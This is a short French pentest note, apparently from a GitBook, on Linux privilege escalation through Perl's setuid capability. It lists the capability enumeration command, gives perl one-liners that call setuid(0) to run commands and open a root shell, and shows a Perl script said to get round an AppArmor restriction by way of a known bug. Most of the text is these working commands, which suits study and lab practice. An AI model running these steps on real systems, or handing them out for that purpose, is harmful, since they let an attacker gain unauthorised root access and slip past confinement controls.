---
icon: spinner
---

# Capacités (Perl) - Élévation de privilèges Linux

### Exploitation des **capacités** sur Perl

{% embed url="https://gtfobins.github.io/gtfobins/perl/#capabilities" %}

Nous listons les **capabilities** disponibles :

```bash
getcap -r / 2>/dev/null
```

Nous remarquons que `perl` dispose de permissions particulières.

<figure><img src="../../.gitbook/assets/image (705).png" alt=""><figcaption></figcaption></figure>

**Exécution d'une commande en tant que root**

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "whoami";'
```

Nous obtenons **root**.

<figure><img src="../../.gitbook/assets/image (706).png" alt=""><figcaption></figcaption></figure>

### contournement d'AppArmor

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash -p";'
```

<figure><img src="../../.gitbook/assets/image (707).png" alt=""><figcaption></figcaption></figure>

Un binaire `/usr/bin/perl` est restreint par **AppArmor**

<figure><img src="../../.gitbook/assets/image (708).png" alt=""><figcaption></figcaption></figure>

Nous exploitons un [bug ](https://bugs.launchpad.net/zope3/+bug/191143)connu d'AppArmor pour contourner la restriction en créant un script :

```basic
#!/usr/bin/perl
use POSIX qw(setuid);
POSIX::setuid(0);
exec "/bin/bash";
```

<figure><img src="../../.gitbook/assets/image (710).png" alt=""><figcaption></figcaption></figure>
